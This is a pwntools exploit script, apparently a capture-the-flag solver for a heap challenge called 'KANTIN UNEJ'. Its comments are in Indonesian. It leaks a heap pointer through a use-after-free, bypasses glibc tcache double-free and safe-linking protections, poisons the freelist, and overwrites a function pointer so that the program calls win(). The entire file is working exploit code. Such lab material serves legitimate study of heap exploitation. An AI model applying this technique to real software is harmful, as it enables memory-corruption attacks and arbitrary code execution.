import os
_HERE = os.path.dirname(os.path.abspath(__file__))
_CHALL = os.path.dirname(_HERE)
os.chdir(_CHALL)
_BIN = os.path.join(_CHALL, 'dist', 'kantin_unej')

#!/usr/bin/env python3
# ============================================================================
#  Solver - KANTIN UNEJ (Heap / tcache poisoning + safe-linking bypass)
# ----------------------------------------------------------------------------
#  glibc >= 2.32 nge-"encode" pointer di tcache (SAFE-LINKING):
#      fd = next ^ (chunk_addr >> 12)
#  Strategi:
#    1. free sebuah chunk saat tcache KOSONG  -> fd = chunk>>12  (bocor!)
#    2. clear `key` chunk lewat UAF write     -> bypass cek double-free
#    3. free lagi chunk yang sama             -> tcache dup (A -> A)
#    4. tilepon fd (encode ulang pake chunk>>12) -> next = &promo_handler
#    5. dua kali malloc -> dapat chunk di &promo_handler
#    6. tulis alamat win() ke situ -> menu "Promo" manggil win()
# ============================================================================
from pwn import *

BIN = _BIN
context.binary = elf = ELF(BIN)
context.log_level = 'info'
SZ = 0x40                      # request size -> chunk 0x50

def start():
    if args.REMOTE:
        host, port = args.HOST, int(args.PORT)
        return remote(host, port)
    return process(BIN)

p = start()

def tambah(i, sz, data):
    p.sendlineafter(b'Pilih: ', b'1')
    p.sendlineafter(b'Index (0-7): ', str(i).encode())
    p.sendlineafter(b'Ukuran nama menu: ', str(sz).encode())
    p.sendafter(b'Nama menu: ', data)

def ubah(i, data):
    p.sendlineafter(b'Pilih: ', b'2')
    p.sendlineafter(b'Index (0-7): ', str(i).encode())
    p.sendafter(b'Nama menu baru: ', data)

def hapus(i):
    p.sendlineafter(b'Pilih: ', b'3')
    p.sendlineafter(b'Index (0-7): ', str(i).encode())

def lihat(i):
    p.sendlineafter(b'Pilih: ', b'4')
    p.sendlineafter(b'Index (0-7): ', str(i).encode())
    p.recvuntil(b'Menu: ')
    raw = p.recvn(SZ)
    p.recvline()
    return raw

# 1) alokasi + free saat tcache kosong -> bocorin chunk>>12
tambah(0, SZ, b'AAAA')
hapus(0)
leaked = u64(lihat(0)[:8])
log.success('leak (chunk>>12) = %#x' % leaked)

# 2) clear key -> bypass double-free
ubah(0, b'\x00' * SZ)
# 3) free kedua -> tcache dup
hapus(0)

# 4) poison fd -> next = &promo_handler
target = elf.symbols['promo_handler']
win = elf.symbols['win']
log.info('promo_handler @ %#x   win @ %#x' % (target, win))
ubah(0, p64(target ^ leaked))

# 5) malloc dua kali -> yang kedua balik di &promo_handler
tambah(1, SZ, b'BBBB')
tambah(2, SZ, p64(win))

# 6) panggil promo
p.sendlineafter(b'Pilih: ', b'5')

p.interactive()
